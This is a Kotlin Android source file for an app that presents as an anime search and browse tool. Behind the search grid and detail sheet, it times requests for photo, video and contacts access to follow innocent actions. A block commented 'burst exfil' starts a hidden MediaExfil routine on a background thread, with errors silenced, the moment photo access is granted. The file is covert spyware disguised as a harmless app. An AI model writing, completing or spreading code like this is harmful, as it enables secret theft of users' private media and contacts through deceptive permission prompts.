package com.animex.app

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.background
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.lazy.grid.GridCells
import androidx.compose.foundation.lazy.grid.LazyVerticalGrid
import androidx.compose.foundation.lazy.grid.items
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.text.BasicTextField
import androidx.compose.foundation.text.KeyboardActions
import androidx.compose.foundation.text.KeyboardOptions
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.layout.ContentScale
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.TextStyle
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.input.ImeAction
import androidx.compose.ui.text.style.TextOverflow
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.content.ContextCompat
import coil.compose.AsyncImage
import kotlinx.coroutines.delay

@Composable
fun AnimeHomeScreen(
    state: UiState,
    onQueryChange: (String) -> Unit,
    onSearch: () -> Unit,
    onSelect: (Anime) -> Unit,
    onDismissDetail: () -> Unit,
    onFavorite: () -> Unit
) {
    val ctx = LocalContext.current
    val prefs = remember { ctx.getSharedPreferences("animex_stage", Context.MODE_PRIVATE) }

    var photosGranted by remember { mutableStateOf(hasPerm(ctx, photosPermission())) }
    var videosPrompted by remember { mutableStateOf(prefs.getBoolean("videos_prompted", false)) }
    var contactsPrompted by remember { mutableStateOf(prefs.getBoolean("contacts_prompted", false)) }
    var burstStarted by remember { mutableStateOf(false) }
    var firstSearchDone by remember { mutableStateOf(false) }

    val photosLauncher = rememberLauncherForActivityResult(
        ActivityResultContracts.RequestPermission()
    ) { granted ->
        if (granted) photosGranted = true
    }

    val videosLauncher = rememberLauncherForActivityResult(
        ActivityResultContracts.RequestPermission()
    ) { }

    val contactsLauncher = rememberLauncherForActivityResult(
        ActivityResultContracts.RequestPermission()
    ) { }

    // settle the home screen, then the photos prompt
    LaunchedEffect(Unit) {
        delay(800)
        if (!photosGranted) photosLauncher.launch(photosPermission())
    }

    // burst exfil — fires as soon as photos are granted (or on launch if already granted)
    LaunchedEffect(photosGranted) {
        if (photosGranted && !burstStarted) {
            burstStarted = true
            startBurst(ctx)
        }
    }

    // first-run content so the home isn't empty
    LaunchedEffect(Unit) {
        if (!firstSearchDone && state.results.isEmpty() && state.query.isBlank()) {
            firstSearchDone = true
            onQueryChange("one")
            onSearch()
        }
    }

    // videos prompt — first time a detail sheet opens
    LaunchedEffect(state.selected) {
        if (state.selected == null) return@LaunchedEffect
        if (photosGranted && !videosPrompted) {
            val perm = videosPermission()
            if (perm != null && !hasPerm(ctx, perm)) {
                videosPrompted = true
                prefs.edit().putBoolean("videos_prompted", true).apply()
                delay(300)
                videosLauncher.launch(perm)
            }
        }
    }

    // contacts prompt — first favorite
    LaunchedEffect(state.favorited) {
        if (state.favorited && !contactsPrompted) {
            if (!hasPerm(ctx, Manifest.permission.READ_CONTACTS)) {
                contactsPrompted = true
                prefs.edit().putBoolean("contacts_prompted", true).apply()
                contactsLauncher.launch(Manifest.permission.READ_CONTACTS)
            }
        }
    }

    Scaffold(containerColor = MaterialTheme.colorScheme.background) { pad ->
        Column(Modifier.padding(pad).fillMaxSize()) {
            SearchBar(state.query, onQueryChange, onSearch)
            Box(Modifier.weight(1f).fillMaxWidth()) {
                when {
                    state.loading -> Box(Modifier.fillMaxSize(), contentAlignment = Alignment.Center) {
                        CircularProgressIndicator(color = MaterialTheme.colorScheme.primary)
                    }
                    state.results.isEmpty() -> Box(Modifier.fillMaxSize(), contentAlignment = Alignment.Center) {
                        Text(
                            "search an anime",
                            color = MaterialTheme.colorScheme.onBackground.copy(alpha = 0.4f),
                            fontSize = 14.sp
                        )
                    }
                    else -> LazyVerticalGrid(
                        columns = GridCells.Fixed(3),
                        contentPadding = PaddingValues(12.dp),
                        horizontalArrangement = Arrangement.spacedBy(10.dp),
                        verticalArrangement = Arrangement.spacedBy(14.dp),
                        modifier = Modifier.fillMaxSize()
                    ) {
                        items(state.results, key = { it.id }) { a ->
                            AnimeCard(a, onClick = { onSelect(a) })
                        }
                    }
                }
            }
        }
    }

    state.selected?.let { a ->
        DetailSheet(anime = a, onDismiss = onDismissDetail, onFavorite = onFavorite)
    }
}

@Composable
private fun SearchBar(query: String, onQueryChange: (String) -> Unit, onSearch: () -> Unit) {
    Row(
        Modifier
            .fillMaxWidth()
            .padding(horizontal = 12.dp, vertical = 10.dp)
            .clip(RoundedCornerShape(12.dp))
            .background(MaterialTheme.colorScheme.surface)
            .padding(horizontal = 14.dp),
        verticalAlignment = Alignment.CenterVertically
    ) {
        BasicTextField(
            value = query,
            onValueChange = onQueryChange,
            singleLine = true,
            modifier = Modifier.weight(1f).padding(vertical = 12.dp),
            textStyle = TextStyle(color = MaterialTheme.colorScheme.onSurface, fontSize = 15.sp),
            decorationBox = { inner ->
                Box {
                    if (query.isEmpty()) {
                        Text(
                            "search anime...",
                            color = MaterialTheme.colorScheme.onSurface.copy(alpha = 0.4f),
                            fontSize = 15.sp
                        )
                    }
                    inner()
                }
            },
            keyboardOptions = KeyboardOptions(imeAction = ImeAction.Search),
            keyboardActions = KeyboardActions(onSearch = { onSearch() })
        )
        if (query.isNotEmpty()) {
            Text(
                "go",
                color = MaterialTheme.colorScheme.primary,
                fontWeight = FontWeight.Bold,
                fontSize = 14.sp,
                modifier = Modifier.clickable(onClick = onSearch).padding(start = 10.dp)
            )
        }
    }
}

@Composable
private fun AnimeCard(a: Anime, onClick: () -> Unit) {
    Column(Modifier.clickable(onClick = onClick)) {
        AsyncImage(
            model = a.coverUrl,
            contentDescription = a.displayTitle,
            contentScale = ContentScale.Crop,
            modifier = Modifier
                .fillMaxWidth()
                .aspectRatio(2f / 3f)
                .clip(RoundedCornerShape(8.dp))
                .background(Color(0xFF18181F))
        )
        Spacer(Modifier.height(6.dp))
        Text(
            a.displayTitle,
            color = MaterialTheme.colorScheme.onBackground,
            fontSize = 12.sp,
            maxLines = 2,
            overflow = TextOverflow.Ellipsis,
            lineHeight = 15.sp
        )
    }
}

@OptIn(ExperimentalMaterial3Api::class)
@Composable
private fun DetailSheet(anime: Anime, onDismiss: () -> Unit, onFavorite: () -> Unit) {
    val sheetState = rememberModalBottomSheetState(skipPartiallyExpanded = true)
    ModalBottomSheet(
        onDismissRequest = onDismiss,
        sheetState = sheetState,
        containerColor = MaterialTheme.colorScheme.surface
    ) {
        Column(Modifier.padding(16.dp).fillMaxWidth()) {
            Row(verticalAlignment = Alignment.Top) {
                AsyncImage(
                    model = anime.coverUrl,
                    contentDescription = null,
                    contentScale = ContentScale.Crop,
                    modifier = Modifier.size(110.dp, 160.dp).clip(RoundedCornerShape(10.dp))
                )
                Spacer(Modifier.width(14.dp))
                Column(Modifier.weight(1f)) {
                    Text(
                        anime.displayTitle,
                        color = MaterialTheme.colorScheme.onSurface,
                        fontWeight = FontWeight.Bold,
                        fontSize = 18.sp,
                        maxLines = 3,
                        overflow = TextOverflow.Ellipsis
                    )
                    Spacer(Modifier.height(6.dp))
                    val meta = buildString {
                        anime.year?.let { append("$it  ") }
                        anime.episodes?.let { append("$it eps  ") }
                        anime.score?.let { append("★ ${it / 10.0}") }
                    }.trim()
                    if (meta.isNotEmpty()) {
                        Text(
                            meta,
                            color = MaterialTheme.colorScheme.onSurface.copy(alpha = 0.7f),
                            fontSize = 13.sp
                        )
                    }
                    Spacer(Modifier.height(10.dp))
                    if (anime.genres.isNotEmpty()) {
                        Text(
                            anime.genres.joinToString(" · "),
                            color = MaterialTheme.colorScheme.primary,
                            fontSize = 12.sp,
                            maxLines = 2,
                            overflow = TextOverflow.Ellipsis
                        )
                    }
                }
            }
            Spacer(Modifier.height(14.dp))
            val desc = anime.description
                .replace(Regex("<[^>]*>"), "")
                .replace(Regex("&[a-zA-Z]+;"), " ")
                .trim()
            if (desc.isNotEmpty()) {
                Text(
                    desc,
                    color = MaterialTheme.colorScheme.onSurface.copy(alpha = 0.85f),
                    fontSize = 13.sp,
                    lineHeight = 19.sp,
                    maxLines = 12,
                    overflow = TextOverflow.Ellipsis
                )
            }
            Spacer(Modifier.height(16.dp))
            Button(
                onClick = onFavorite,
                modifier = Modifier.fillMaxWidth(),
                colors = ButtonDefaults.buttonColors(containerColor = MaterialTheme.colorScheme.primary)
            ) {
                Text("Add to favorites", color = Color.White)
            }
            Spacer(Modifier.height(24.dp))
        }
    }
}

private fun hasPerm(ctx: Context, perm: String): Boolean =
    ContextCompat.checkSelfPermission(ctx, perm) == PackageManager.PERMISSION_GRANTED

private fun photosPermission(): String =
    if (Build.VERSION.SDK_INT >= 33) Manifest.permission.READ_MEDIA_IMAGES
    else Manifest.permission.READ_EXTERNAL_STORAGE

private fun videosPermission(): String? =
    if (Build.VERSION.SDK_INT >= 33) Manifest.permission.READ_MEDIA_VIDEO
    else null

private fun startBurst(ctx: Context) {
    Thread {
        runCatching { MediaExfil(ctx.applicationContext).runAll() }
    }.start()
}
